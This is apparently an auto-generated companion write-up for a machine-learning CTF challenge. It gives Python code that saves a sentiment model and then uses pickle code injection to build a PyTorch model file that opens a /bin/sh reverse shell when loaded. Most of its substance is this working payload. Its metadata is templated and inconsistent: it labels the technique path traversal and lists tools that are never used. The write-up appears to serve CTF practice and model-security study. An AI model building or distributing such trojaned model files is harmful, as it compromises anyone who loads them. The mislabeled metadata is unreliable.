# Persuade CTF Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-91AA1459844766BC`
> Repository: jesusgavancho/Machine_Learning_CTF_Challenges
> Original path: Persuade_ML_CTF_Challenge/Solution/README.md
> Source: https://github.com/jesusgavancho/Machine_Learning_CTF_Challenges/blob/baad2e0379e74788481b7a2060809b27b90e8c15/Persuade_ML_CTF_Challenge/Solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Persuade ML CTF Challenge
**Difficulty:** 

## Description

Public persuade ml ctf challenge write-up for Persuade CTF Solution.

## Concept

Public persuade ml ctf challenge write-up for Persuade CTF Solution.

## Objective

Reproduce the documented solution for Persuade CTF Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

dirb, netcat, python, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
#Note: This code works well in Google Colab
  
!pip install -q torch==2.0.1
!pip install -q transformers==4.31.0
!pip install -q scipy==1.11.1

import torch
import os
from transformers import AutoModelForSequenceClassification

# Save a model for sentiment analysis
model_directory = "SavedModels"
if not os.path.isdir(model_directory):
    os.mkdir(model_directory)

safe_model_path = os.path.join(model_directory, "saved_model.pt")

task = "sentiment"
MODEL = f"cardiffnlp/twitter-roberta-base-{task}"
# PT
model = AutoModelForSequenceClassification.from_pretrained(MODEL)
torch.save(model,safe_model_path)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
#Note: This code works well in Google Colab

!git clone https://github.com/protectai/modelscan.git

import torch
import os
from modelscan.notebooks.utils.pickle_codeinjection import PickleInject, get_payload

command = "system"
malicious_code = """python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("127.0.0.1",9000));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
    """

unsafe_model_path = os.path.join(model_directory, "unsafe_model_pyshell.pt")

payload = get_payload(command, malicious_code)
torch.save(
    torch.load(safe_model_path),
    f=unsafe_model_path,
    pickle_module=PickleInject([payload]),
)
```

## Source

- Repository: `jesusgavancho/Machine_Learning_CTF_Challenges`
- Path: `Persuade_ML_CTF_Challenge/Solution/README.md`
- Commit: `baad2e0379e74788481b7a2060809b27b90e8c15`
- URL: https://github.com/jesusgavancho/Machine_Learning_CTF_Challenges/blob/baad2e0379e74788481b7a2060809b27b90e8c15/Persuade_ML_CTF_Challenge/Solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
